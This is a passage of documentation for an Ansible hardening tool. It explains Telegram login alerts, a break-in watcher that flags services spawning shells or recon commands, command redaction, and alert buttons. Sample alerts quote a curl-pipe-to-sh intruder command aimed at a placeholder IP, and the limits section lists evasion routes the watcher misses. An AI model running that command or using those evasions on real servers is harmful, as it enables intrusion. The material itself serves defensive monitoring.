Partial runs with tags:

```bash
ansible-playbook -i inventory site.yml -l myserver --tags ssh
ansible-playbook -i inventory site.yml -l myserver --tags fail2ban
ansible-playbook -i inventory site.yml -l myserver --tags backups
ansible-playbook -i inventory site.yml -l myserver --tags detection
ansible-playbook -i inventory site.yml -l myserver --tags cage
ansible-playbook -i inventory site.yml -l myserver --tags "firewall,report"
```

`fail2ban` is the fail2ban part of role 03 alone, without the ufw part
(`firewall` runs both). Role 05's nginx jails are updated by runs that
include `app`; `--skip-tags fail2ban` leaves them alone too.

The read-only checks run with every tag, and the plan lists only the
roles the tags select. A wrong value in any role's variables stops any
run; a role's checks of the server stop a run only when it includes that
role.

## Login alerts (role 08)

**Off by default**, on existing and new servers. With
`detection_enabled: true` the server sends you a Telegram message when
someone logs in. It only tells you. It never ends a session, bans an
address or locks an account. (With the buttons of 0.9 you can do that
yourself from the message: see [Buttons (0.9)](#buttons-09).)

```yaml
detection_enabled: true
detection_quiet_ssh_keys:      # `ssh-keygen -lf ~/.ssh/id_ed25519.pub` prints the fingerprint
  - { fingerprint: "SHA256:...", label: "my laptop" }
```

It needs `telegram_bot_token` and `telegram_chat_id`. Without them the
run stops before it changes anything (R08-1): alerts that cannot go out
would be worse than none.

### What sends a message

| Login | A message? |
|---|---|
| On the console (`login`: a screen, a serial or KVM console) | Always. Nothing makes it quiet. |
| SSH as root | Always, except with a key on your quiet list. A root login with a password always sends one. |
| SSH as another account | Yes, unless its key or the account is on your quiet list. |
| `su` to root; `sudo -i`, `sudo -s`, `sudo bash` to root | Always. (Not when root itself started it: that is counted in the daily message, not sent.) |
| `su` or `sudo` to another account | Yes, unless that account is on your quiet list. |
| Webmin | Root always; another account unless it is on your quiet list. |
| Another program that opens a login session through PAM | Root always; another account unless it is on your quiet list. The message names the program. |

`detection_quiet_accounts` is a list of account names (never root).
`detection_quiet_ssh_keys` is a list of key fingerprints; a login with
one of them is quiet for any account. Put the key that auto_sec's own
runs log in with there, or every run sends you a message. Quiet logins
are counted in the daily message.

A message looks like this:

```
auto_sec login alert: myserver
root logged in over SSH with a PASSWORD
from: 203.0.113.5
time: 2026-11-26 09:14:03 UTC (10:14:03 CET server time)
seen by: login hook and journal
```

No login alert holds a password, the token or a command's arguments.
(Break-in alerts do show commands, with every word hidden that could be a
password: see [Break-in alerts](#break-in-alerts-role-08).) Several
logins at once come as one message. If Telegram cannot be reached, the
sender tries again for 10 minutes. After that it keeps one line per
login and sends those lines with the next message that does go out.

### Two sensors

- **The login hook.** One line in `/etc/pam.d/common-session` runs a
  small script when a login session opens: the console, SSH, `su`,
  `sudo -i`. The script writes one small file into a folder only root
  can read, and exits. It runs no other program and makes no network
  call. The line is `optional` and has a 1-second limit, so a hook that
  is missing, broken or hanging cannot block a login. A hanging hook
  can delay a login by 1 second.
- **The journal reader.** A service that follows the journal for the
  lines `sshd`, `login`, `su` and `sudo` write, and Webmin's. It knows
  how an SSH login was made (a password, or which key), and it sees
  `sudo -s` and `sudo bash`, which open no login session.

The sender joins both into one message per login. When only one of the
two saw a login, the message says so.

With `detection_login_hook: false` only the journal reader is installed
and no PAM file is touched.

### How the PAM line gets there

auto_sec never edits a PAM file itself. It installs a profile
(`/usr/share/pam-configs/auto-sec-login-alert`) and lets Debian's own
`pam-auth-update` add the one line. First the preflight tries that on a
copy, with the server's own `pam-auth-update`, and the run stops before
any change when:

- the server's pam-auth-update has no `--root` option (R08-P3). It
  ignores an option it does not know, so the trial would be a real run.
  auto_sec does not start it then;
- your common PAM files have hand edits inside pam-auth-update's blocks
  (R08-P1). pam-auth-update would refuse them, and auto_sec does not
  force it. The message offers `detection_login_hook: false`;
- a profile of another package is waiting to be applied (R08-P2);
- the trial does not add exactly the one line (R08-P4), or a line with
  the hook's name is already there and auto_sec did not write it
  (R08-P5);
- a PAM file of yours reads a user's own environment file
  (`pam_env.so user_readenv=1`) before the common session lines
  (R08-P6). The hook runs as root with PAM's environment, so there a
  user could hand root a variable of their own. Stock Ubuntu and Debian
  do not do this;
- the real PAM files changed while the trial ran (R08-P7). The trial
  writes only its copy, and checks afterwards that this is true.

The real change runs under the same automatic undo as an SSH change.
It covers the five common PAM files, pam-auth-update's own records and
the profile. Then two logins are tested: `su` on the server, and a
brand-new SSH login from your computer. If a test fails or the
connection is lost, the files go back as they were. In local mode
(Ansible running on the server itself) only the `su` test runs, and the
plan says so (N08-8).

pam-auth-update also notes the enabled profiles in debconf's database,
as it does for every package. The undo does not cover that note. It
does not need to: pam-auth-update decides from the files (see
SECURITY.md).

On Ubuntu 22.04, pam-auth-update cannot try a new profile on a copy.
There the trial of the profile runs later: after the profile file is in
place, under the undo, and before pam-auth-update runs for real (N08-6).

### Is it alive?

- The run that installs or changes detection sends a **test message**
  and prints its id. Look for that id in your chat.
  `-e detection_test_alert=true` sends one on any run.
- **One message a day** at `detection_heartbeat_time` says that detection
  is running, with the counts of the last day. If it stops coming,
  detection is dead or the server cannot reach Telegram.
- On the server: `sudo auto-sec-detect status`.
- **Every run** reads that status and says in the plan and in the report
  either `detection: on, last alive message <time>` or
  `detection: DEAD since <time>` (W08-2).

### Who watches the watcher

- Each service restarts by itself.
- When one stops or fails, a small unit of its own sends "the watcher
  was stopped". Not at shutdown, and not while an auto_sec run works on
  detection (the checker waits for the end of that run too).
- A checker runs every 5 minutes on a timer of its own. It asks: do the
  two sensors and the sender run, is the hook's line still in PAM, does
  the queue move, did the last daily message go out, can messages be
  sent? With break-in alerts on it also asks whether the break-in
  watcher runs. With the buttons on it also asks whether their listener
  runs and gets answers, and whether a pressed button waits. When
  something is wrong it sends its own message, and again every hour
  until it is fixed.
- The two services check in turn that the checker's timer still runs.
- After a boot the checker says that the server started again.

**The limits.** If the server cannot reach Telegram, no message can tell
you so: only the missing daily message can. Whoever is root on the
server can switch all of this off, or change it. Login alerts tell you
about a login you did not expect. They do not stop a careful intruder
who is already root, and nothing outside the server checks it yet.

### What it puts on the server

| What | Where |
|---|---|
| The program (root only) | `/usr/local/sbin/auto-sec-detect` |
| The login hook (root only; not with `detection_login_hook: false`) | `/usr/local/sbin/auto-sec-login-hook` |
| The settings, with the Telegram token (0600) | `/etc/auto-sec/detect.conf` |
| The PAM profile and its one line | `/usr/share/pam-configs/auto-sec-login-alert`, `/etc/pam.d/common-session` |
| Eight units and five links that start them at boot | `/etc/systemd/system/auto-sec-*` |
| The queue and the state (root only) | `/var/spool/auto-sec/events`, `/var/lib/auto-sec/detect` |
| The automatic undo, if it is not there yet | `/usr/local/sbin/auto-sec-ssh-guard` and its boot unit |

The plan lists every one of them before the first is written. Each file
carries a header line; auto_sec changes or removes a file only while
that line is there. A file with one of these names that auto_sec did not
write stops the run (R08-3). From then on the server calls
`api.telegram.org`, and nothing else.

### Taking it out again

`detection_enabled: false` removes nothing, like every other setting in
auto_sec. To take login alerts out, set it to `false` and run once with:

```bash
ansible-playbook -i inventory site.yml -l myserver -e detection_remove=true
```

It has a switch of its own because login alerts put a line into files
that every login reads, and keep a secret on the server. Nobody should
have to take that line out by hand, and a watcher should not disappear
because of a default.

- The plan lists every file, link and folder that goes, and the plan id
  and your OK work as for any change.
- One last message says that login alerts are being taken out.
- The PAM line goes with `pam-auth-update --remove`, under the automatic
  undo and with the same login tests. Afterwards the common PAM files
  are byte for byte what they were before the install. If something
  else changed them since, the plan says which files.
- A file is deleted only while it still carries auto_sec's header line.
- Break-in alerts go with it when they are installed: the watcher, its
  files and what it learned. (To take out only those and keep login
  alerts, see [Taking break-in alerts out](#taking-break-in-alerts-out).)
- The buttons go with it too when they are installed. What a button did
  stays as it is: a key that was locked stays locked (see
  [Switching it off, and taking it out](#switching-it-off-and-taking-it-out)).
- What stays: the automatic undo (roles 02 and 03 use it too), and two
  folders if they are empty: `/var/lib/auto-sec` and
  `/etc/systemd/system/paths.target.wants`.

## Break-in alerts (role 08)

**Off by default**, on existing and new servers. New in 0.8.

Login alerts watch the doors: they tell you when someone logs in. A
break-in through a hole uses no door. A web app, or another program with
a flaw in it, runs the intruder's commands. Nobody logs in, so login
alerts stay silent.

Break-in alerts watch what the server does. With
`detection_breakin: true` one more root service, the break-in watcher,
tells you on Telegram:

1. when a service starts a program it never started before;
2. when something changes in a place intruders use to come back;
3. when a login looks around.

It only tells you. It stops no program, ends no session and blocks
nothing. (With the buttons of 0.9 you can stop a service or lock a key
yourself from the message: see [Buttons (0.9)](#buttons-09).)

```yaml
detection_enabled: true     # break-in alerts send through the sender of the login alerts
detection_breakin: true
```

Without `detection_enabled: true` the run stops before it changes
anything (R08-9).

### Alert 1: a service starts a program

The watcher asks the Linux kernel about every program that is started,
and which service started it.

| What | For example | When a message comes |
|---|---|---|
| **A dangerous sign.** A service runs a program from `/tmp`, `/var/tmp`, `/dev/shm` or `/run/user`, or a program that is on no disk (from memory) | `/tmp/x`, and also a script there that is handed to a shell: `sh /tmp/x.sh` | At once, from the first minute |
| **A dangerous sign.** A service that answers the network starts a command line or a download tool for the first time | A web app, a web server or a database starts `sh`, `bash`, a shell script, `python3 -c ...`, `curl`, `wget` or `nc` | At once, from the first minute |
| **A dangerous sign.** A service that answers the network looks around | `id`, `whoami`, `uname -a`, `ps` and `cat /etc/passwd` within a minute (the mark is 5 inspection commands of 4 different kinds, two of them of the kind "who am I") | At once, from the first minute |
| **Something new.** A service starts a program it never started before | Any service, any program | After the learning time |

A message looks like this:

```
auto_sec break-in alert: myserver
The service pm2-root.service started a command line:
- sh -c "id; curl -s http://203.0.113.9/x.sh | sh"
started by: node
time: 2026-12-03 14:02:11 UTC (15:02:11 CET server time)
A network service that starts a command line is what a break-in through a hole looks like.
If this was not a deploy or a change of yours, look at the server now.
```

- Each pair of service and program sends its message once. Several new
  programs of one service in a short time come as one message.
- "A service that answers the network" is decided for the whole
  service. When one of its processes listens on a TCP port, or is a
  known server program (nginx, apache2, node, java, php-fpm, postgres,
  mysqld, redis-server and others), every program of that service
  counts.
- The SSH server is left out of the second and third sign. Its command
  lines are logins, and login alerts tell you about those.
- **After a boot.** A server starts things at boot that it starts at no
  other time. So in the first 10 minutes after a boot, "something new"
  is not an alert. The programs that were new at this boot are kept in
  a list of their own, and a note names each of them when the 10
  minutes are over (more than one message when the list is long; 200
  programs at most for one boot). At the next boot they are silent. At
  any other time they are still new. The dangerous signs are alerts at
  any time, also right after a boot.
- An app that starts command lines every day anyway (for example with
  `sh -c`) sends one message for each new kind in its first days: one
  for the shell, one for `curl`. After that they are known for this
  service and send none. If such an app also looks around by itself,
  that is told once for each new kind of command, not every day.

### Alert 2: the places intruders use to come back

After getting in, an intruder wants to be able to come back. There are
only a few places for that, and they rarely change on a healthy server.
Once a minute the watcher compares them with what it saw the last time.

| Place | What a message says |
|---|---|
| SSH keys: `authorized_keys` of root and of every account, and the key files the SSH server's `AuthorizedKeysFile` setting names | "A new SSH key can log in as root", with the key's fingerprint |
| The SSH server's settings | "The SSH server's settings were changed" |
| Accounts | "A new account", "The account ... has user id 0, the same rights as root", "... now has administrator rights", "... got a password", "The password of ... was changed" |
| sudo rules (and doas, polkit) | "A new sudo rule", "The sudo rules were changed" |
| Scheduled jobs (cron, at, timers) | "A new scheduled job", "A new timer" |
| Services, also the units and timers users keep in their own homes | "A new service", "A service was changed", "A service was set to start at boot" |
| Files that run at every start or login: `/etc/ld.so.preload`, `/etc/profile.d`, `.bashrc`, `/etc/pam.d`, `~/.ssh/environment`, `~/.pam_environment`, `~/.forward`, `~/.procmailrc` and others | "A file that every program loads was changed", "The login settings were changed", "A new file that runs at every login" |
| The system's own hook folders: kernel modules (`modprobe.d`), `tmpfiles.d`, sysctl, `binfmt.d`, xinetd and inetd, network hooks, `bash_completion.d` | "A new file that runs by itself", "A file that runs by itself was changed" |
| systemd's own settings, which hand a setting or an environment to every service: `system.conf` and `user.conf`, their folders `system.conf.d` and `user.conf.d` (in `/etc/systemd` and `/run/systemd`), and the environment generators | "A new file that runs by itself", "A file that runs by itself was changed" |

```
auto_sec break-in alert: myserver
Something changed in a place intruders use to come back:
- A new SSH key can log in as root: ED25519 SHA256:... (comment: none) in /root/.ssh/authorized_keys
- A new scheduled job: /etc/cron.d/x
seen: 2026-12-03 14:03:40 UTC (15:03:40 CET server time) (changed within the last minute)
If this was not you, look at the server now.
```

- The first look only writes down what is there. Messages come for
  changes from then on.
- A removed file, key or account sends no message.
- A file that an update changed sends no message. The watcher compares
  it with the checksum that Debian's package records hold.
- A watched file that other accounts can suddenly write sends a message
  too.
- A file system that an account mounted over a watched place, or one of
  a kind that may never answer (FUSE, NFS, CIFS and their like), is not
  looked into: the watcher would hang there. That is told once, as an
  alert: "A file system is mounted over ...: auto_sec cannot look into
  it." What lies behind the mount is not seen.
- Keys that a program hands out (`AuthorizedKeysCommand` in the SSH
  server's settings) are not seen. `sudo auto-sec-breakin status` says
  so when that setting is in use.
- Of one key file the watcher reads the first megabyte and 2000 keys.
  A file that holds more is told once: "The key file ... holds more
  than auto_sec reads (...): a key further down can log in and is not
  seen here. Look at this file."
- This alert also catches an intruder who starts no new program at all.

**What your own auto_sec run changes.** A run of yours changes watched
places too: a unit file, a sudo rule. Such a change sends no alert at
that moment in three cases: while an auto_sec run works on detection,
while a login with a key on your quiet list is in its first 60 minutes,
and in the first 15 minutes after the watcher was installed. The change
is not lost. As soon as that time is over, you get **one short message
that lists what changed**:

```
auto_sec: myserver
Watched places changed while auto_sec itself was at work (a run, a quiet login, or the first 15 minutes after the watcher was installed):
- A service was changed: /etc/systemd/system/auto-sec-alert.service
from 2026-12-03 14:10:02 UTC (15:10:02 CET server time) to 2026-12-03 14:10:02 UTC (15:10:02 CET server time)
Nothing to do if that was your auto_sec run. If no run was going on then, look at the server now.
```

So a run of yours that changes a watched place gives you one such
message. The next plan and the report list these changes as well
(N08-11).

### Alert 3: a login looks around

Someone logs in and, within a minute, runs many inspection commands: who
am I, which system, which programs, which connections. Someone who just
got in often does this first. The mark is 8 such commands of 5 different
kinds within 60 seconds, two of them of the kind "who am I" (`id`,
`whoami`, `sudo` and the like).

```
auto_sec alert: myserver
The SSH login of root from 203.0.113.5 is looking around:
9 inspection commands in 40 seconds (id, uname, ps, ss, find, ...)
time: 2026-12-03 14:05:20 UTC (15:05:20 CET server time)
Someone who just got in often does this first. If this login was you, all is well.
```

- A login with a key on your quiet list sends none. auto_sec's own runs
  look around a lot.
- Your own login without such a key does send one, when you run that
  many inspection commands.
- `detection_breakin_recon: false` switches this alert off.

### The learning time

A server starts hundreds of programs a day by itself: scheduled jobs,
updates, its own services. The watcher must know them before it can call
a program "new".

- **For the first 7 days it learns** (`detection_breakin_learning_days`,
  1 to 30). It writes down which service starts which program, and sends
  no "something new" message.
- **Dangerous signs, changes in the watched places and logins that look
  around send a message from the first minute**, also while it learns.
- At its first start the watcher says that it is on, and until when it
  learns. When learning ends, one message gives the numbers ("auto_sec
  now knows 213 programs of 41 services").
- The services that install updates start new programs all the time.
  They are left out of "something new". Dangerous signs still count for
  them.
- A job that runs less often than the learning time is long (once a
  month, say) was not seen while the watcher learned. The first time it
  runs afterwards it is new: one message, and then it is known.
- What systemd itself starts for a service (the commands in its unit
  file) is learned and judged too. One case is kept apart: a start
  command that systemd runs as root, and what that process starts in
  its first minute. A shell among those is no dangerous sign, and the
  learned list shows such a program as `<program> (started by systemd)`.
- A boot is a special case: see "After a boot" above.
- **Every run puts the learned list into the report.** Read it before
  you trust it: a break-in during the learning days is learned as
  normal, unless it showed a dangerous sign. On the server:
  `sudo auto-sec-breakin learned`.
- `detection_breakin_ignore_units` takes a service out of alert 1
  completely, dangerous signs included. It is for a service like a CI
  runner that runs scripts from `/tmp` all day: list only services you
  know. Alerts 2 and 3 are not touched by it.

### Commands are shown, passwords are not

A command line can hold a secret that someone typed into it, for example
a database password. So a message does not show a command the way it was
typed. It shows the words that are harmless by their shape and their
place, and hides every other word as `***`.

**Always hidden:**

- what follows a switch whose name says "secret": `--password`,
  `--token`, the `-p` of mysql and the like;
- the `user:password@` part of an address, and the values after its `?`;
- what `echo`, `printf`, `htpasswd` and their like print or store;
- the pattern of `grep`, `sed` and `awk`;
- code given to `python -c`, `perl -e`, `php -r` or `node -e`. A message
  shows `[code hidden: N characters; addresses in it: ...]` in its place;
- the text of a here-document.

**Shown:**

- the program's name, and its switches;
- IP addresses, and addresses (URLs) of known kinds, with the parts of
  them that look like words or file names;
- plain file paths in the server's real top folders, like `/tmp/x`;
- loose names and short numbers, but only next to a short list of plain
  system tools: `id`, `ps`, `ls`, `cat`, `chmod`, `kill`, `systemctl`,
  `useradd`, `apt-get`, `tar` and some more;
- the sub-command of a program that has sub-commands (`docker run`,
  `git push`), and the value of a switch that is known as harmless when
  it looks like a name (`ssh -p 2222`, `docker run --name web`).

**Everything else is hidden.** Next to every other program (mysql,
curl, npm, a program auto_sec does not know) a loose word becomes
`***`, whatever it is. A long command is shown with its beginning and
its end.

Three examples. The first is an intruder's command: it stays readable,
exactly as it was typed.

```
typed:  sh -c "id; curl -s http://203.0.113.9/x.sh | sh"
shown:  sh -c "id; curl -s http://203.0.113.9/x.sh | sh"

typed:  mysql -u shop -pS3cretLab99 shop
shown:  mysql -u *** -p*** ***

typed:  python3 -c '...'      (66 characters of code that open a connection to 203.0.113.9)
shown:  python3 -c "[code hidden: 66 characters; addresses in it: 203.0.113.9]"
```

- **The price.** Harmless words are hidden too. In the mysql example the
  account and the name of the database are hidden with the password.
- **The limits, said plainly.** A password **is shown** when it is a
  loose word and:
  - looks exactly like a plain file path in a real folder
    (`./backup.sh /var/secret/pass`);
  - looks exactly like an IP address, also with a login name in front
    (`./backup.sh 10.20.30.40`, `./backup.sh bob@10.20.30.40`);
  - looks like a host name with a known ending (`./backup.sh secret.io`);
  - looks like an internet address whose parts look like words
    (`./backup.sh http://example.com/go/hunter2`);
  - looks like a switch (`./backup.sh --correct-horse`);
  - stands next to a plain system tool that takes names (`cat hunter2`);
  - is the value of a switch that is known as harmless, and looks like
    a name (`ssh -p WORD`, `docker run --name WORD`, `curl --proxy WORD`);
  - is the first loose word behind a program with sub-commands, or
    stands where a program's name stands (`vault hunter2`,
    `python3 -m hunter2`);
  - is written as `$NAME` in shell text outside single quotes. It is
    then shown as the variable the shell reads (`./backup.sh $ecret123`).
- One more limit: auto_sec reads a command the way it expects the
  program to read it. A program it reads wrongly can show more than it
  should. So the rule hides whatever it is not sure of.
- **How it was tested.** The rule has a test of its own
  (`tests/detection/semantics/test_show.py`): 769 commands that people
  really type, each with secrets of 164 shapes, 125,347 tries, and no
  secret shown outside the limits above. 7,136 made-up passwords in 24
  places, 171,241 tries, and nothing of a password shown, whole or in
  pieces. 38 of 38 intruder commands stay readable.
- **An independent reviewer broke the first version of this rule.** It
  was built again. The reviewer then tried the new one in two rounds,
  the second with 14.5 million tries with wrappers and quoting. What
  that found is fixed and is in the tests now. A rule like this has
  limits. They are the list above, and more may exist.
- **Do not open an address that an alert shows.** It is most likely the
  intruder's own server. Telegram turns it into a link, and a tap would
  call that server from your phone.
- If a message ever shows a secret: change that secret, and report the
  kind of command (not the secret) as an issue.
- To see what a message would show:
  `sudo auto-sec-breakin show mysql -u shop -pS3cretLab99 shop`.
- `detection_breakin_commands: false`: messages show only the program's
  path, no command.

### Is the watcher alive?

- **Every run** reads the watcher's own status and says it in the plan
  and in the report: `break-in alerts: learning until <time> (213
  programs of 41 services known)`, `break-in alerts: on since <day>`, or
  `break-in alerts: DEAD since <time>` (W08-2).
- The daily "still alive" message has two more lines: the watcher's own
  line, and how many break-in alerts and logins that looked around the
  last day had.
- On the server: `sudo auto-sec-breakin status`.
- The watcher restarts by itself. When it stops or fails, the message
  "the watcher was stopped" names its unit, and the checker of the login
  alerts says so again within 5 minutes if it stays down. A watcher that
  is down does not make login alerts "dead": they work without it.
- If Telegram cannot be reached, a break-in message keeps its full text
  and is tried again for a day. When it goes out late, its last line
  says so: `(sent late: this notice waited since <time>)`. After a day,
  or when more than 50 wait, it is kept as one line, and that line goes
  out as soon as Telegram can be reached again.

### What it puts on the server

| What | Where |
|---|---|
| The watcher (root only) | `/usr/local/sbin/auto-sec-breakin` |
| Its settings (0600; no secret is in them) | `/etc/auto-sec/breakin.conf` |
| One unit, and the link that starts it at boot | `/etc/systemd/system/auto-sec-breakin-watch.service` |
| What it learned and what it saw in the watched places (root only) | `/var/lib/auto-sec/breakin` |
| One small file per login, which the sender writes for the watcher: was this login quiet? (root only) | `/var/lib/auto-sec/detect/logins` |

The plan lists every one of them before the first is written. What
break-in alerts do **not** touch: no package is installed, and no audit
system is needed. No PAM file changes. There is no firewall rule, no
account and no setting of your web app or database.

How it is kept safe:

- **It cannot block or slow a program.** It only receives notices from
  the kernel (process events and fanotify notifications). If the watcher
  dies, the server runs on as before.
- Its unit is locked down: no network at all, write access only to its
  own folder and the queue, and a memory limit of 200 MB.
- It starts no shell, and nothing it reads on the server is ever run.
- The password field of `/etc/shadow` is never kept, shown or sent (see
  SECURITY.md).

What it costs, measured with this watcher on GitHub's Ubuntu 22.04 and
24.04 test machines (the job `breakin-live`; a service starts 2,000
short programs there, four at a time): 0.12 to 0.20 thousandths of a
second of processor time per started program, and 22 to 24 MB of
memory. The watcher's count went up by exactly those 2,000 programs and
the shell that started them, and the kernel lost no notice. A normal
server starts a few programs per second, so this is far below 1% of one
processor. The highest memory value that systemd recorded for the
watcher in the whole test was 52 MB; the limit in its unit is 200 MB.
On a real server it held 27 MB a minute after its first start. An
earlier lab version of the watcher saw 20,000 of 20,000 programs under
a heavier load.

### The limits, said plainly

1. **It notices a break-in after its first command, not before.** Nobody
   logs in, so nothing can ask you first.
2. **Whoever is root on the server can switch it off:** stop the
   watcher, delete what it learned, change its program. You then get
   "the watcher was stopped", unless they block that too. A daily
   message that stops coming is then the only sign left.
3. **An app that runs as root gives the intruder root at once.** Running
   each web app under its own limited account is the most useful next
   step. auto_sec does not do that for you.
4. **An intruder who starts no new program and changes none of the
   watched places is not seen.** For example one who only reads data
   from inside the web app.

   **Three ways stay open, and no rule of auto_sec closes them** (5, 6
   and 7):
5. **Code that runs inside a program the service already uses.** A
   script that is handed to a known interpreter (`sh /srv/app/x.sh`,
   `python3 /var/www/up/x.py`, a file in the app's own folder) is not a
   new program. It is a dangerous sign only when it lies in `/tmp` or a
   folder like it. The same holds for code that reaches an interpreter
   through its input or its environment: `sh < file`, `curl ... | sh`,
   `source x.sh`, `BASH_ENV`, `NODE_OPTIONS`, `LD_PRELOAD`. Only the
   start of the interpreter is seen. A script that is started directly
   (`./x.sh`) is judged.
6. **An intruder who gets in during the learning days and keeps away
   from the dangerous signs.** What they start is learned as normal,
   like everything else. Read the learned list in the report.
7. **A place to stay that is not on the list of alert 2.**

   More limits:
8. **A program the service already starts is not looked into.** auto_sec
   remembers which file a service starts, not what is in it. A known
   program whose content was changed is not seen.
9. **Programs inside containers (Docker), and programs of a user's own
   systemd (`systemctl --user`), are counted, not judged.**
10. **A service that answers only through a UNIX socket or UDP** (your
    own app behind nginx, say), and is not one of the known server
    programs, is not seen as a network service. Its command lines and
    its looking around are no dangerous signs. It still gets "something
    new" after the learning time.
11. **A break-in through the SSH server itself** is not covered by the
    signs for network services. What it starts looks like a login.
12. **A shell that systemd itself starts as root for a service** (a
    start command in its unit file), and what that process starts in
    its first minute, is no dangerous sign.
13. **A name can be borrowed.** A program's name is its path as the
    process itself sees the file system. A process that builds a view
    of its own (a user namespace with mounts of its own, which many
    servers allow every account) can put its file at the path of a
    known program. Who can change where a path leads in the moment
    between a start and the watcher's look can make a script look like
    one the service already runs. And a script that ends very fast is
    learned, or told, by its interpreter's name (`sh`, `python3`).
14. **A command line is what a program says about itself**, read a
    moment after its start. A process that is gone by then, or rewrites
    its own command line at once, shows nothing. A program that is gone
    before anybody could look, and leaves no trace, is only counted.
15. **After a boot**, what is new in the first 10 minutes comes as a
    note, not as an alert, and the note holds 200 programs at most. What
    it has no room for is new again at the next boot.
16. **A file system that auto_sec cannot look into** (mounted by an
    account over a watched place, or FUSE, NFS and their like) hides
    what lies behind it. The mount is told once. A FUSE file system
    that an account mounted itself is not watched for program starts;
    `status` names it. Keys from an `AuthorizedKeysCommand` are not
    seen either.
17. **A login's own start messages** (the greeting that runs at every
    SSH login) do not count as "looking around". A process that the
    watcher never saw start is judged by what `/proc` shows of it, and
    a process can forge that.
18. **A password in a command is shown** in the nine cases listed under
    "Commands are shown, passwords are not" above.
19. **Your own logins** without a quiet key also send "is looking
    around" when you run many inspection commands.
20. **An app that starts command lines every day anyway** (for example
    with `sh -c`) sends one message for each new kind in its first days.
    After that the shell is known for this service. An intruder's
    command line through that app is then no dangerous sign by itself.
    Looking around, a program from `/tmp` and a new program still are
    told.
21. **It does not prevent a break-in.** Fast updates and a limited
    account for the web app do that.

One more thing you should hear from us. Independent reviews found ways
around the first version of the watcher, and broke the first version of
the rule that hides passwords. Both were built again and tried again
before the release. More ways may exist. Break-in alerts make a
break-in much harder to hide. They do not make it impossible.

### Switching it on

1. Set `detection_breakin: true` in the server's `host_vars`, next to
   `detection_enabled: true`.
2. Read the plan first (`-e autosec_plan_only=true`). On a server that
   has login alerts already it looks like this:

   ```
   08 detection: write: folders, root only (0700): /var/lib/auto-sec/breakin
                 write: /usr/local/sbin/auto-sec-breakin
                 replace: /etc/auto-sec/detect.conf (0600): ...; break-in alerts: on
                 write: /etc/auto-sec/breakin.conf (0600): learning time 7 days; commands in messages: shown with passwords hidden; a message when a login looks around: yes; services left out: none
                 write: /etc/systemd/system/auto-sec-breakin-watch.service
                 restart: auto-sec-alert.service: the sender (restart)
                 restart: auto-sec-login-watch.service: the journal reader (restart)
                 start: auto-sec-breakin-watch.service: the break-in watcher (start at boot) (start)
                 network-call: from now on, from the server to api.telegram.org: a message when a service runs a program from /tmp or from memory, ...
                 network-call: one test message now, from the server to api.telegram.org
   ```

3. The read-only checks try the kernel first. Break-in alerts need two
   kinds of notices from it (process events and fanotify). Every Ubuntu
   and Debian kernel has both; some containers and VPS types do not
   allow them. There the run stops before it changes anything (R08-8).
4. After the run the watcher must answer as running, or the run stops
   and says where to look (M08-7). Login alerts are proven before that.
5. The first message says "Break-in alerts are on", and until when the
   watcher learns. About 15 minutes later one more message may list the
   watched places that this run itself changed after the watcher's first
   look, for example `/etc/pam.d/common-session` when the login hook was
   installed in the same run.

### Taking break-in alerts out

`detection_breakin: false` removes nothing, like every other setting in
auto_sec. A watcher that an earlier run installed stays, keeps working
and is kept up to date, and the plan says so (N08-10). To take it out,
set `detection_breakin: false`, leave `detection_enabled: true`, and run
once with:

```bash
ansible-playbook -i inventory site.yml -l myserver -e detection_breakin_remove=true
```

(With `detection_breakin: true`, or without login alerts on, the run
stops before it changes anything: R08-10.)

- The plan lists every file, link and folder that goes, and the plan id
  and your OK work as for any change.
- One last message says that break-in alerts are being taken out.
- Login alerts stay and keep working. No PAM file is touched.
- What the watcher learned is deleted too. A later install learns again
  from the start.
- A file is deleted only while it still carries auto_sec's header line.
- `-e detection_remove=true` takes out everything at once: login alerts
  and break-in alerts.

### Not in this release

- The alerts themselves still only tell you. Ending a login, stopping a
  service and locking a key from the message came with 0.9: see
  [Buttons (0.9)](#buttons-09). Ending one single program from the
  message is not there.
- Judging programs inside containers, and programs of a user's own
  systemd. They are counted.
- Servers that check each other, so that a silent server is noticed
  from outside.

## Buttons (0.9)

**Off by default**, on existing and new servers. New in 0.9.

Until now an alert only tells you. You read it, open a laptop, log in
and act. That can take an hour. With `detection_buttons: true` some
alerts get buttons. You press one in Telegram, say "Yes" with a second
tap, and the server does that one thing.

```yaml
detection_enabled: true     # the buttons are under the alerts
detection_breakin: true     # needed for "Stop" and "Lock this key"
detection_buttons: true
```

Without `detection_enabled: true` the run stops before it changes
anything (R08-11).

### What each button does

| Alert | Button | What the server does |
|---|---|---|
| A login alert for an SSH login | **Not me** | Ends that login's session, and the other open sessions that used the same key. Locks the SSH key that was used, when the login was made with a key. Blocks the address of the login for a while, through fail2ban's `sshd` jail, when that jail is active |
| A login alert for a console login | **Not me** | Ends that login's session |
| A break-in alert: a service started something | **Stop \<service\>** | Stops the whole service (`systemctl stop`). A website is then down until you start it again |
| A break-in alert: a new SSH key can log in | **Lock this key** | Switches that key off |
| A break-in alert: a login looks around | **Not me** | The same as for the login |

No button: a login with `su`, `sudo` or Webmin, a login through a door
auto_sec does not know, an alert that could not be sent in time and
comes later as one line, the daily message, problem messages, and a
service on the never-stop list (below).

A message with buttons ends with the line "Buttons work for 24 hours."
A button can do what this table lists and nothing else. It can never
run a command that somebody typed.

### The two taps

1. You tap a button. Nothing is done yet. The buttons under the message
   change to **Yes: Not me** and **No**.
2. You tap **Yes** within a minute, from the same account. Telegram shows
   "Working on it. The result comes as a message."
3. A new message says what was done, at what time, and by whose press.
   It also names what could not be done.

**No** puts the first buttons back, and nothing is done. A "Yes" that
comes later than a minute does nothing either: tap the button again.

### Who may press

- The Telegram accounts you name in `detection_buttons_users`, by their
  numbers.
- When you name none and your chat is a private chat with the bot: the
  chat itself. That is your own account.
- When you name none and the chat is a group or a channel: **nobody**.
  The plan says so (N08-12). To learn your number, press a button once.
  Telegram then shows: "This Telegram account may not press auto_sec's
  buttons on myserver. Its number is 111111111." Put that number into
  `detection_buttons_users` and run again.

A press counts only in the chat of the alerts, only for an alert that
this server sent in the last 24 hours, and only once.

### One bot for one server

**One Telegram bot can serve the buttons of one server only.** A bot
hands each press to the one program that asks first. With the same
bot's token on two servers with buttons, a press reaches the wrong
server, or none. So make a bot of its own for each server with buttons
(in Telegram: BotFather), and put its token into that server's
`host_vars`. The plan says this at every run with the buttons on
(N08-15). Servers without buttons can go on sharing a bot.

The same holds for any other program that asks Telegram with this bot:
it stops the buttons. The checker tells you after 10 minutes: "another
program is using this Telegram bot ..., so the buttons do not work".

